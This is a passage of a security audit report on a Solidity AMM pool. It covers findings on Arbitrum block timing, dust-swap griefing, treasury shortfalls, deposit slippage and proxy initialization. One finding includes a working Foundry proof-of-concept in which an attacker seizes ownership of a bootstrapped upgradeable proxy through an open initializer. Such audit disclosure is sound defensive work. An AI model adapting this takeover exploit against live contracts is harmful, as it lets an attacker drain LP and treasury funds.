function _isStateStale(PoolCoreStorage.Layout storage core, uint48 latestUpdateBlock) private view returns (bool) {
    return block.number >= uint256(latestUpdateBlock) + uint256(core.blockDelay);
}
```

The same `block.number` is used to:

- stamp each update (`Pool.sol:92`);
- check the operator's push deadline (`Pool.sol:80`);
- check the router's taker deadline and quote validity (`PropAMMRouter.sol:167`, `:250`);
- check LP valuation freshness (`ValuationLib.sol:21`).

The delivered configuration deploys the pool on Arbitrum One: `config/42161/deploy.pool.json` has native X against USDC with `initialize: true`. So `blockDelay` starts at the initializer default of 2 (`PoolUUPS.sol:21`).

On Arbitrum, `block.number` does not return the Arbitrum block number. Arbitrum's documentation ("Block numbers and time") says it returns a value close to the Ethereum (L1) block number, updated every 13 to 15 seconds and occasionally longer. It also says block-number timing is unreliable over periods of minutes. The Arbitrum block number is available only through `ArbSys(100).arbBlockNumber()`, and it is what RPC clients see in receipts.

This has three consequences on the delivered Arbitrum pool:

1. **Units.** Freshness is `block.number < latestUpdateBlock + blockDelay` (`Pool.sol:234`, `PeripheryLib.sol:238`). With the default `blockDelay = 2`, an anchor on Arbitrum stays fresh for the rest of the current L1-number interval plus one full interval: up to about 26 to 30 seconds, and never less than one sync interval. On a 2-second-block chain the same setting gives 2 to 4 seconds. The smallest settable value (1, since `setBlockDelay()` rejects 0, `Pool.sol:200-201`) keeps an anchor fresh only until the L1-derived number next ticks, from almost nothing up to about 15 seconds, spanning many Arbitrum blocks.
2. **Uneven windows.** `block.number` holds the same value across many Arbitrum blocks and then jumps. How long an anchor stays fresh depends on where in that L1 interval it was pushed, not on the configured delay.
3. **Deadlines that never expire.** Off-chain tooling that builds `pushDeadline`, `maxBlockNumber` or `validUntilBlock` from the block number an Arbitrum RPC reports gets a value far above the L1-derived `block.number` the contracts compare against. Such a deadline never expires, so a delayed `upd()` can land late and is then stamped fresh.

## Location of Affected Code

File: [src/libraries/PeripheryLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PeripheryLib.sol)

- `_isStateStale()` (L237-L239)

File: [src/Pool.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/Pool.sol)

- `upd()` (L79-L95)
- `setBlockDelay()` (L200-L204)
- `isFresh()` (L232-L235): `fresh = block.number < uint256(core.state.latestUpdateBlock) + uint256(core.blockDelay);` (L234)

File: [src/PropAMMRouter.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/PropAMMRouter.sol)

- `swap()` (L153-L206): `if (block.number > maxBlockNumber) revert TakerDeadlineExpired();` (L167)
- `_readRegistryQuote()` (L237-L251)

File: [src/libraries/ValuationLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/ValuationLib.sol)

- `currentPriceWad()` (L20-L25)

File: [src/PoolUUPS.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/PoolUUPS.sol)

- `initialize()` (L17-L25): `core.blockDelay = 2;` (L21)

## Impact

On the Arbitrum deployment, the freshness window that limits stale-anchor trading and stale LP valuation is longer than the same setting gives on other chains, and uneven.

The developers have stated that on Arbitrum their "operator bots and takers use L2 metrics as their reference for timing". If that means deadlines and validity are built from L2 block numbers, then `pushDeadline`, `maxBlockNumber` and `validUntilBlock` sit far above the L1-derived `block.number` the contracts compare against, so none of them ever expires:

- a registry quote stays installable through `router.swap()` for as long as it is the lane's unconsumed quote, whatever its age, and is stamped fresh when installed;
- a delayed operator update is accepted late and stamped fresh.

If the registry lane lags the direct pushers (an updater outage, or a lane updated less often), the price step an installed quote introduces is bounded only by how far the market has moved since the quote was written, not by a validity window.

## Recommendation

Measure freshness and deadlines in a unit that means the same thing on every chain. Either:

- store `block.timestamp` at each update and enforce a maximum age in seconds, with deadlines as timestamps; or
- read the chain-native block number through a small adapter (`ArbSys(100).arbBlockNumber()` on Arbitrum, `block.number` elsewhere) and use it for the update stamp, freshness and every deadline.

```diff
-        return block.number >= uint256(latestUpdateBlock) + uint256(core.blockDelay);
+        return _chainBlockNumber() >= uint256(latestUpdateBlock) + uint256(core.blockDelay);
```

Also document for off-chain operators which block number the deadline parameters are compared against.

## Team Response

Fixed.

# [L-01] Dust Swap Consumes the Single-Use Registry Quote

## Severity

Low Risk

## Description

Each registry quote is valid for only one successful swap, regardless of the swap amount. `PropAMMRouter.swap()` updates `lastConsumedSeq` before executing the swap, and there is no minimum swap size.

Consequently, an attacker can front-run a legitimate taker with a dust swap, consume the registry sequence, and cause the legitimate transaction to revert with `InvalidRegistryQuote`.

Although single-use quotes are intentional, permissionless consumption through dust swaps is not mitigated.

## Location of Affected Code

File: [src/PropAMMRouter.sol#L165-L170](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/PropAMMRouter.sol#L165-L170)

```solidity
RegistryQuote memory q = _validateQuoteRequest(tokenIn, tokenOut, amountIn);
// code
if (block.number > maxBlockNumber) revert TakerDeadlineExpired();
lastConsumedSeq = q.seq;

if (IERC20(tokenIn).balanceOf(address(this)) < amountIn) revert InsufficientInput();
```

File: [src/PropAMMRouter.sol#L249-L250](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/PropAMMRouter.sol#L249-L250)

```solidity
valid = q.anchorPrice != 0 && q.seq != 0 && q.validUntilBlock != 0 && uint48(word1 >> 48) == q.seq && word1 >> 96 == 0
    && block.number <= q.validUntilBlock && q.seq > lastConsumedSeq;
```

## Impact

An attacker can repeatedly consume newly published quotes using dust swaps, preventing legitimate takers from accessing the pool until another quote is published. This can disrupt integrations and cause large swaps to fail.

## Recommendation

Allow multiple swaps per sequence with a cumulative notional limit, enforce a minimum swap size, or restrict quote consumption to authorized aggregators.

## Team Response

Acknowledged.

# [L-02] Treasury Shortfalls Can Block Fully Backed LP Withdrawals

## Severity

Low Risk

## Description

LP withdrawal execution combines principal and accrued yield into a single payout, but the yield component must be fully covered by the corresponding treasury token balance.

`debitTreasuryFees()` reverts if the requested yield exceeds the treasury balance of either token. Consequently, a withdrawal can fail even when the pool has sufficient reserves to cover the LP's entire principal.

The market maker will top up reserves before executing underfunded principal withdrawals. However, a direct reserve top-up does not increase the treasury accounting balance used to fund yield. Furthermore, another LP can claim treasury funds between a treasury top-up and the intended withdrawal because `claimFees()` is not pause-gated.

## Location of Affected Code

File: [src/libraries/FeeAccountingLib.sol#L35-L42](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/FeeAccountingLib.sol#L35-L42)

```solidity
function debitTreasuryFees(FeeManagerStorage.Layout storage self, uint256 amountX, uint256 amountY) public {
    if (amountX > uint256(self.treasuryFeesX) || amountY > uint256(self.treasuryFeesY)) {
        revert IFeeManagerErrors.FeeManager__NoFees();
    }

    if (amountX > 0) self.treasuryFeesX -= amountX.toUint112();
    if (amountY > 0) self.treasuryFeesY -= amountY.toUint112();
}
```

File: [src/libraries/PositionManagerLib.sol#L416-L419](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol#L416-L419)

```solidity
fees.creditTreasuryFees(withdrawalState.penaltyPayout.amountX, withdrawalState.penaltyPayout.amountY);
fees.debitTreasuryFees(withdrawalState.yieldPayout.amountX, withdrawalState.yieldPayout.amountY);

core.sendSync(tokenX, tokenY, amountOutX, amountOutY, request.recipient);
```

## Impact

Fully backed LP principal withdrawals can remain blocked because of insufficient treasury yield balances. Separate top-ups can also be consumed by other LP claims before the intended withdrawal executes.

## Recommendation

Allow principal withdrawals independently of unpaid yield, or restore partial treasury payouts with the remaining yield recorded as debt. Make treasury top-ups and intended withdrawals atomic.

## Team Response

Acknowledged.

# [L-03] Deposit Slippage Checks Do Not Protect Minted Wealth

## Severity

Low Risk

## Description

The deposit execution logic assigns the entire requested deposit amounts to `usedX` and `usedY`, then checks them against `minUsedX` and `minUsedY`.

Since these values are always equal to the requested amounts, the checks provide no protection against changes in the pool price between `requestDeposit()` and `executeDeposit()`.

The minted wealth is calculated using the execution-time price without a corresponding minimum-wealth constraint.

## Location of Affected Code

File: [src/libraries/PositionManagerLib.sol#L305-L318](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol#L305-L318)

```solidity
execState.usedX = execState.amountX;
execState.usedY = execState.amountY;
// code

if (execState.usedX < execState.minUsedX || execState.usedY < execState.minUsedY) {
    revert IPositionManagerErrors.PM__MinUsedNotMet();
}
// code
wealthMinted = _computeDepositWealth(core, tokenX, tokenY, usedX112, usedY112);
```

## Impact

A depositor cannot protect the value of their deposit against price changes between request and execution. The owner can execute the deposit at a price that results in substantially less wealth being minted than expected.

## Recommendation

Introduce a `minWealth` parameter and validate the minted wealth against it during deposit execution.

## Team Response

Fixed.

# [L-04] A Dust Deposit Request Can Indefinitely Block LP Configuration Updates

## Severity

Low Risk

## Description

`setLpConfig()` reverts whenever the LP has a pending deposit request. However, `requestDeposit()` only rejects requests where both deposit amounts are zero. There is no meaningful minimum deposit requirement.

A configured depositor can therefore repeatedly submit a minimal deposit request immediately before the owner attempts to update the LP configuration, causing `setLpConfig()` to revert.

The owner must cancel the pending request and execute the configuration change atomically to avoid the repeated race.

## Location of Affected Code

File: [src/libraries/PositionManagerLib.sol#L82-L84](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol#L82-L84)

```solidity
if (positions.lpStates[lp].depositRequest.status == REQUEST_PENDING) {
    revert IPositionManagerErrors.PM__RequestExists();
}
```

File: [src/libraries/PositionManagerLib.sol#L496-L509](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol#L496-L509)

```solidity
function _validateDepositRequest(PositionManagerStorage.Layout storage positions, address lp, uint256 amountX, uint256 amountY) private view {
    if (amountX == 0 && amountY == 0) revert IPositionManagerErrors.PM__ZeroAmount();
    // code
}
```

## Impact

A configured depositor can repeatedly prevent the owner from changing LP configuration, including rotating compromised depositors or changing the LP's APR, by continually submitting minimal deposit requests.

## Recommendation

Allow the owner to update LP configuration independently of pending deposits.

## Team Response

Acknowledged.

# [L-05] Anyone Can Take Ownership of a Bootstrapped Pool Because an Empty-Data Upgrade Leaves `PoolUUPS.initialize` Open

## Severity

Low Risk

## Description

`PoolBootstrapImplementation` lets a proxy be deployed before the final pool implementation is known. Its `bootstrap(initialOwner)` sets the owner behind a private storage flag, but it is not an OpenZeppelin `initializer`, so the proxy's `Initializable` version stays `0`.

```solidity
// src/PoolBootstrapImplementation.sol:20-26
function bootstrap(address initialOwner) external {
    _checkProxy();
    if (_bootstrapped()) revert BootstrapAlreadyInitialized();
    _setBootstrapped();
    if (initialOwner == address(0)) revert OwnableInvalidOwner(address(0));
    _transferOwnership(initialOwner);
}
```

The final implementation's initializer is gated only by that version and has no caller check:

```solidity
// src/PoolUUPS.sol:17-25
function initialize(address initialOwner) external initializer {
    __PositionManager_init(initialOwner);
    ...
}
```

The repository's upgrade script sends empty upgrade data whenever a config sets `initialize: false` with no `initCalldata`:

```solidity
// script/UpgradePoolUUPSImplementation.s.sol:119-123
function _upgradeData(UpgradeConfig memory cfg) internal pure returns (bytes memory data) {
    if (cfg.initCalldata.length != 0) return cfg.initCalldata;
    if (!cfg.initialize) return bytes("");
    return abi.encodeCall(PoolUUPS.initialize, (cfg.initialOwner));
}
```

So when the owner of a bootstrapped proxy upgrades it to `PoolUUPS` with empty data, the pool keeps the bootstrap owner, but `initialize()` is still open. Any caller can then call `initialize(attacker)`. `__PositionManager_init()` overwrites the owner, and `_authorizeUpgrade()` (`onlyOwner`) hands the attacker full upgrade authority.

Skipping the initializer also leaves `blockDelay` at `0` and the pool unpaused, while the APR accounting marker stays unset. Every price read is stale until the owner reconfigures the pool. A natural owner reaction is to call `initialize()` themselves, which is a public race against any observer.

The delivered upgrade configs use `initialize: false` with empty `initCalldata`, so the repository's own tooling performs this kind of upgrade. On-chain, one of the proxies those configs target was deployed through the bootstrap path, and the live proxies currently read `_initialized = 1`, so they are not exposed today. The path stays open for every future bootstrap-deployed pool, and the scripts give the owner no warning.

## Location of Affected Code

File: [src/PoolBootstrapImplementation.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/PoolBootstrapImplementation.sol)

- `bootstrap()` (L20-L26)

File: [src/PoolUUPS.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/PoolUUPS.sol)

- `initialize()` (L17-L25)
- `_authorizeUpgrade()` (L27)

File: [script/UpgradePoolUUPSImplementation.s.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/script/UpgradePoolUUPSImplementation.s.sol)

- `run()` (L37-L73): upgrade data built and passed to `upgradeToAndCall()` (L44-L56)
- `_upgradeData()` (L119-L123)

File: [script/utils/PoolUUPSConfig.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/script/utils/PoolUUPSConfig.sol)

- `_initData()` (L88-L93)

## Impact

After an empty-data upgrade of a bootstrapped proxy, the first caller of `initialize()` takes ownership and upgrade authority from the legitimate owner. They can then install any implementation and move all pool assets: LP reserves, treasury and partner fees, and pending deposits. The owner is locked out of `upgradeToAndCall()`.

## Proof of Concept

The test deploys the proxy through the bootstrap path, as the deploy script's bootstrap branch does (`PoolUUPSConfig._initData()`). The owner then upgrades to `PoolUUPS` with empty data, as the delivered upgrade script does for `initialize: false` with empty `initCalldata` (all four delivered `upgrade.pool.uups.json` files set exactly that).

- **Harm test:**
  1. An unprivileged attacker calls `initialize(attacker)` and becomes `owner()`.
  2. The legitimate owner's `upgradeToAndCall()` reverts with `OwnableUnauthorizedAccount(owner)`.
  3. The attacker upgrades the proxy to its own implementation.
- **Control:** the same upgrade carries `initialize(owner)` calldata. The attacker's `initialize()` reverts with `InvalidInitialization`, the owner keeps the proxy, and the attacker's upgrade reverts.

**How to run:** Save the file below as `test/poc/PoC_BootstrapEmptyUpgrade.t.sol` in the repository root, then run:

```bash
forge test --match-path test/poc/PoC_BootstrapEmptyUpgrade.t.sol -vv
```

```solidity
// SPDX-License-Identifier: SEE LICENSE IN LICENSE
pragma solidity 0.8.31;

import { Test } from "forge-std/Test.sol";
import { console2 } from "forge-std/console2.sol";
import { Initializable } from "@openzeppelin/contracts-upgradeable/proxy/utils/Initializable.sol";
import { MockERC20 } from "@/mock/MockERC20.sol";
import { PoolBootstrapImplementation } from "@/PoolBootstrapImplementation.sol";
import { PoolUUPS } from "@/PoolUUPS.sol";
import { PoolUUPSProxy } from "@/PoolUUPSProxy.sol";

/// An empty-data upgrade of a bootstrapped pool proxy leaves PoolUUPS.initialize open to any caller.
contract BootstrapEmptyUpgradePoC is Test {
    bytes32 internal constant ERC1967_IMPLEMENTATION_SLOT = 0x360894a13ba1a3210667c828492db98dca3e2076cc3735a920a3ca505d382bbc;

    address internal owner = makeAddr("owner");
    address internal operator = makeAddr("operator");
    address internal attacker = makeAddr("attacker");

    MockERC20 internal token0;
    MockERC20 internal token1;
    PoolBootstrapImplementation internal bootstrapImpl;
    PoolUUPSProxy internal proxy;
    PoolUUPS internal poolImpl;

    address internal victim;
    address internal harmBefore;
    address internal harmAfter;
    address internal controlBefore;
    address internal controlAfter;

    function setUp() public {
        // Pool tokens, as in the project's own PoolUUPS test.
        token0 = new MockERC20("Token0", "T0");
        token1 = new MockERC20("Token1", "T1");

        // Deploy script bootstrap branch: ERC1967 proxy with bootstrap(owner) as constructor data (PoolUUPSConfig._initData).
        vm.startPrank(owner);
        bootstrapImpl = new PoolBootstrapImplementation();
        proxy = new PoolUUPSProxy(address(bootstrapImpl), abi.encodeCall(PoolBootstrapImplementation.bootstrap, (owner)));
        // Final PoolUUPS implementation the owner will upgrade to (implementationOwner == owner, as in config/8453).
        address[] memory operators = new address[](1);
        operators[0] = operator;
        poolImpl = new PoolUUPS(address(token0), address(token1), owner, operators);
        vm.stopPrank();

        // The victim is the pool proxy itself.
        victim = address(proxy);
    }

    /// Who controls the pool proxy: its stored Ownable owner.
    function measure(address a) internal view returns (address) {
        return PoolUUPS(payable(a)).owner();
    }
    function test_harm_emptyDataUpgradeLetsAnyoneTakeOwnership() external {
        // Starting state: the bootstrapped proxy is owned by the protocol owner.
        harmBefore = measure(victim);
        assertEq(harmBefore, owner, "bootstrap owner");
        // The attacker deploys an implementation of its choice (any PoolUUPS build).
        vm.prank(attacker);
        PoolUUPS attackerImpl = new PoolUUPS(address(token0), address(token1), attacker, _attackerOperators());

        // TRIGGER: owner upgrades to PoolUUPS with empty data (UpgradePoolUUPSImplementation with initialize:false).
        vm.prank(owner);
        PoolBootstrapImplementation(payable(victim)).upgradeToAndCall(address(poolImpl), "");
        // Attacker (unprivileged EOA) calls the still-open initializer and becomes owner.
        vm.prank(attacker);
        PoolUUPS(payable(victim)).initialize(attacker);
        assertEq(PoolUUPS(payable(victim)).owner(), attacker, "attacker owns the proxy");
        console2.log("owner() before takeover:", harmBefore);
        console2.log("owner() after attacker initialize:", PoolUUPS(payable(victim)).owner());
        console2.log("attacker:", attacker);
        // The legitimate owner has lost upgrade authority.
        vm.prank(owner);
        vm.expectRevert(abi.encodeWithSignature("OwnableUnauthorizedAccount(address)", owner));
        PoolUUPS(payable(victim)).upgradeToAndCall(address(poolImpl), "");
        // The attacker installs its own implementation.
        vm.prank(attacker);
        PoolUUPS(payable(victim)).upgradeToAndCall(address(attackerImpl), "");
        assertEq(address(uint160(uint256(vm.load(victim, ERC1967_IMPLEMENTATION_SLOT)))), address(attackerImpl), "attacker impl installed");
        console2.log("ERC1967 implementation after attacker upgrade:", address(uint160(uint256(vm.load(victim, ERC1967_IMPLEMENTATION_SLOT)))));
        console2.log("attacker implementation:", address(attackerImpl));

        // Measurement: who controls the proxy now.
        harmAfter = measure(victim);
        assertNotEq(harmAfter, harmBefore);
    }
    function test_control_upgradeWithInitializeCalldata() external {
        // Starting state: the bootstrapped proxy is owned by the protocol owner.
        controlBefore = measure(victim);
        assertEq(controlBefore, owner, "bootstrap owner");
        // The attacker deploys an implementation of its choice (any PoolUUPS build).
        vm.prank(attacker);
        PoolUUPS attackerImpl = new PoolUUPS(address(token0), address(token1), attacker, _attackerOperators());

        // HONEST: owner upgrades to PoolUUPS carrying initialize(owner) calldata (initialize:true).
        vm.prank(owner);
        PoolBootstrapImplementation(payable(victim)).upgradeToAndCall(address(poolImpl), abi.encodeCall(PoolUUPS.initialize, (owner)));
        PoolUUPS pool = PoolUUPS(payable(victim));
        // The attacker's initialize is rejected: the proxy is already initialized.
        vm.startPrank(attacker);
        vm.expectRevert(Initializable.InvalidInitialization.selector);
        pool.initialize(attacker);
        assertEq(pool.owner(), owner, "owner keeps the proxy");
        console2.log("control: owner() after attacker initialize attempt:", pool.owner());
        // The attacker cannot install its implementation.
        vm.expectRevert(abi.encodeWithSignature("OwnableUnauthorizedAccount(address)", attacker));
        pool.upgradeToAndCall(address(attackerImpl), "");
        vm.stopPrank();
        assertEq(address(uint160(uint256(vm.load(victim, ERC1967_IMPLEMENTATION_SLOT)))), address(poolImpl), "pool impl kept");

        // Measurement: who controls the proxy now.
        controlAfter = measure(victim);
        assertEq(controlAfter, controlBefore);
    }

    function _attackerOperators() internal view returns (address[] memory operators) {
        operators = new address[](1);
        operators[0] = attacker;
    }
}
```

**Output:**

```text
No files changed, compilation skipped

Ran 2 tests for test/poc/PoC_BootstrapEmptyUpgrade.t.sol:BootstrapEmptyUpgradePoC
[PASS] test_control_upgradeWithInitializeCalldata() (gas: 5210095)
Logs:
  control: owner() after attacker initialize attempt: 0x7c8999dC9a822c1f0Df42023113EDB4FDd543266

[PASS] test_harm_emptyDataUpgradeLetsAnyoneTakeOwnership() (gas: 5218508)
Logs:
  owner() before takeover: 0x7c8999dC9a822c1f0Df42023113EDB4FDd543266
  owner() after attacker initialize: 0x9dF0C6b0066D5317aA5b38B36850548DaCCa6B4e
  attacker: 0x9dF0C6b0066D5317aA5b38B36850548DaCCa6B4e
  ERC1967 implementation after attacker upgrade: 0x959951c51b3e4B4eaa55a13D1d761e14Ad0A1d6a
  attacker implementation: 0x959951c51b3e4B4eaa55a13D1d761e14Ad0A1d6a

Suite result: ok. 2 passed; 0 failed; 0 skipped; finished in 2.08ms (623.94µs CPU time)

Ran 1 test suite in 9.68ms (2.08ms CPU time): 2 tests passed, 0 failed, 0 skipped (2 total tests)
```

## Recommendation

Make `bootstrap()` consume the OpenZeppelin initializer, so the version is set for the life of the proxy, and have the final pool use a `reinitializer(n)` for its one-time setup:

```diff
-    function bootstrap(address initialOwner) external {
+    function bootstrap(address initialOwner) external initializer {
         _checkProxy();
-        if (_bootstrapped()) revert BootstrapAlreadyInitialized();
-        _setBootstrapped();
         if (initialOwner == address(0)) revert OwnableInvalidOwner(address(0));
         _transferOwnership(initialOwner);
     }
```

```diff
-    function initialize(address initialOwner) external initializer {
+    function initialize(address initialOwner) external reinitializer(2) {
+        if (owner() != address(0)) _checkOwner();
```

In `UpgradePoolUUPSImplementation`, refuse empty upgrade data when the current implementation is `PoolBootstrapImplementation`, or when the proxy's `Initializable` version is `0`.

## Team Response

Acknowledged.

# [I-01] Accrued Yield Bypasses the Position's Fee Recipient and the Claim Cooldown When Paid Out Through a Withdrawal

## Severity

Informational Risk

## Description

Yield has a designated destination. `claimFees()` pays only the position's `feeRecipient`, and only after the claim cooldown:

```solidity
// src/libraries/PositionManagerLib.sol:192-194, :202
if (lastClaim != 0 && block.timestamp < uint256(lastClaim) + claimCooldown_) {
    revert IPositionManagerErrors.PM__ClaimCooldown();
}
...
core.sendSync(tokenX, tokenY, claimState.amountX, claimState.amountY, claimState.feeRecipient);
```

The README describes the same rule: "The payout is transferred to the position's `feeRecipient`" (README.md:157).

A withdrawal pays the position's pending yield together with principal to `request.recipient`, an address the position operator chooses freely when it requests the withdrawal (`PositionManagerLib.sol:148`):

```solidity
// src/libraries/PositionManagerLib.sol:409, :419
(uint256 amountOutX, uint256 amountOutY) = _collectWithdrawalYieldAndCompose(withdrawalState);
...
core.sendSync(tokenX, tokenY, amountOutX, amountOutY, request.recipient);
```

No claim cooldown is checked on this path (the withdrawal is executed by the owner while paused, so this is a role-boundary gap rather than something the operator can do alone). When the LP config separates the operator from the fee recipient, the yield the config assigns to `feeRecipient` goes to wherever the operator points the exit.

The README says yield is "paid together with principal" on withdrawal (README.md:149). It does not say that the configured `feeRecipient` is skipped for that yield.

## Location of Affected Code

File: [src/libraries/PositionManagerLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol)

- `requestWithdrawal()` (L132-L156): operator-chosen `recipient` recorded on the request (L136-L155)
- `claimFees()` (L176-L207)
- `_finalizeWithdrawal()` (L398-L423)

## Impact

The `feeRecipient` role does not hold on exit: the operator decides who receives accrued yield, and the claim cooldown does not apply. No funds leave the position's own parties.

## Recommendation

Pay the yield leg of a withdrawal to `pos.fee.feeRecipient` and the principal leg to `request.recipient`. If paying both legs to one recipient is the intended design, document it next to the claim flow.

## Team Response

Acknowledged.

# [I-02] A `Y`-Mode Withdrawal Reverts on a Stale Price It Never Uses

## Severity

Informational Risk

## Description

Every withdrawal reads the current price first, whatever the payout mode:

```solidity
// src/libraries/PositionManagerLib.sol:436
state.settlePriceWad = ValuationLib.currentPriceWad(core, tokenX, tokenY);
```

`currentPriceWad()` reverts with `ValuationLib__StalePrice` when the anchor is older than `blockDelay` (`ValuationLib.sol:20-23`).

For `WithdrawalMode.Y`, the payout does not use the price at all. Position wealth is already denominated in `Y`:

```solidity
// src/libraries/ValuationLib.sol:78-80
if (mode == WithdrawalMode.Y) {
    return (0, amountYFromWealth(wealthWad, yDecimals));
}
```

`executeWithdrawal()` runs only while the pool is paused. So a `Y`-only exit, which needs no price, still needs an operator to push a fresh `upd()` during the pause. If operators are not pushing, for example while the pool is paused after a price incident, `Y`-mode exits cannot execute, though nothing in their payout depends on the price.

## Location of Affected Code

File: [src/libraries/PositionManagerLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol)

- `_prepareWithdrawalPayouts()` (L425-L444)

File: [src/libraries/ValuationLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/ValuationLib.sol)

- `currentPriceWad()` (L20-L25)
- `convertWealthToPayout()` (L61-L86)

## Impact

Exits that are price-independent depend on operator liveness for no reason. This is a liveness dependency, with no loss of funds.

## Recommendation

Read the price only when the mode needs it:

```diff
-  state.settlePriceWad = ValuationLib.currentPriceWad(core, tokenX, tokenY);
+  if (mode != WithdrawalMode.Y) state.settlePriceWad = ValuationLib.currentPriceWad(core, tokenX, tokenY);
```

For `Y`-mode exits, `settlePriceWad` then stays 0, so `WithdrawalExecuted` (`PositionManagerLib.sol:420-422`) reports no price for them. Document that, or emit the price only when it was read.

## Team Response

Acknowledged.

# [I-03] `consumeDepositRequest` Leaves the Request Status to Its Caller, Unlike `cancelDepositRequest`

## Severity

Informational Risk

## Description

`PoolLib` has two functions that close a pending deposit request. Only one of them sets the request's status.

`cancelDepositRequest()` marks the request as cancelled:

```solidity
// src/libraries/PoolLib.sol:40-43
function cancelDepositRequest(PositionManagerStorage.Layout storage positions, address lp) public returns (uint112 amountX, uint112 amountY) {
    IPositionManager.DepositRequest storage req = positions.lpStates[lp].depositRequest;

    req.status = REQUEST_CANCELLED;
```

`consumeDepositRequest()` zeroes the amounts, limits and deadline and reduces the pending totals, but never touches `status`:

```solidity
// src/libraries/PoolLib.sol:56-69
function consumeDepositRequest(PositionManagerStorage.Layout storage positions, address lp) public returns (uint112 amountX, uint112 amountY) {
    IPositionManager.DepositRequest storage req = positions.lpStates[lp].depositRequest;

    amountX = req.amountX;
    amountY = req.amountY;

    req.amountX = 0;
    req.amountY = 0;
    req.minUsedX = 0;
    req.minUsedY = 0;
    req.deadline = 0;
    positions.pendingDepositX -= amountX;
    positions.pendingDepositY -= amountY;
}
```

Today the only caller sets `REQUEST_EXECUTED` before it reaches `consumeDepositRequest()`:

```solidity
// src/libraries/PositionManagerLib.sol:125-129
IPositionManager.DepositRequest storage req = positions.lpStates[lp].depositRequest;
if (req.status != REQUEST_PENDING) revert IPositionManagerErrors.PM__InvalidRequestStatus();

req.status = REQUEST_EXECUTED;
return _executeDepositCore(core, positions, tokenX, tokenY, lp);
```

The behaviour is correct as written. The risk is that two sibling functions split the same job differently: any new caller of `consumeDepositRequest()` that does not set the status first leaves a request marked `Pending` with zero amounts. `requestDeposit()` and `setLpConfig()` both revert with `PM__RequestExists` while a request is pending (`PositionManagerLib.sol:82-84`, `:501-503`), so that LP could neither deposit again nor be reconfigured until the empty request was cancelled.

## Location of Affected Code

File: [src/libraries/PoolLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PoolLib.sol)

- `cancelDepositRequest()` (L40-L54)
- `consumeDepositRequest()` (L56-L69)

File: [src/libraries/PositionManagerLib.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/libraries/PositionManagerLib.sol)

- `executeDeposit()` (L115-L130): status check and `REQUEST_EXECUTED` write (L125-L129)

## Impact

No impact on the current code. This is a maintenance hazard: closing a request is split between `PoolLib` and its caller, so the invariant "a consumed request is not pending" depends on every caller remembering to set the status.

## Recommendation

Set `req.status = REQUEST_EXECUTED` inside `consumeDepositRequest()`, matching `cancelDepositRequest()`, and remove the separate write from `executeDeposit()`. Alternatively, document on `consumeDepositRequest()` that the caller must set the status first.

## Team Response

Acknowledged.

# [I-04] `PoolUUPS.initialize` Duplicates the Pool Constructor's Defaults With Hard-Coded Literals

## Severity

Informational Risk

## Description

The default block delay, its event and the initial pause are written twice, once in the `Pool` constructor for the implementation and once in `PoolUUPS.initialize()` for the proxy:

```solidity
// src/Pool.sol:71-73
PoolCoreStorage.layout().blockDelay = 2;
emit IPoolEvents.BlockDelaySet(2);
_pause();
```

```solidity
// src/PoolUUPS.sol:21-24
core.blockDelay = 2;
emit IPoolEvents.BlockDelaySet(2);

_pause();
```

The two copies match today. However, the default block delay appears as the literal `2` in four places. The delivered tests pin both paths to the same defaults today (`test/PoolUUPS.t.sol:51-52`), but a future change to one path (for example a new default delay, or another field that a fresh pool must set) can still leave proxy pools and the implementation with different starting state unless the tests are updated with it.

## Location of Affected Code

File: [src/Pool.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/Pool.sol)

- `constructor()` (L50-L74): default block delay, its event and the initial pause (L71-L73)

File: [src/PoolUUPS.sol](https://github.com/Lunarbase-Lab/LunarBasePMM/blob/a56cfccc3477baaaaac61db7f4fb7cb75aacd68b/src/PoolUUPS.sol)

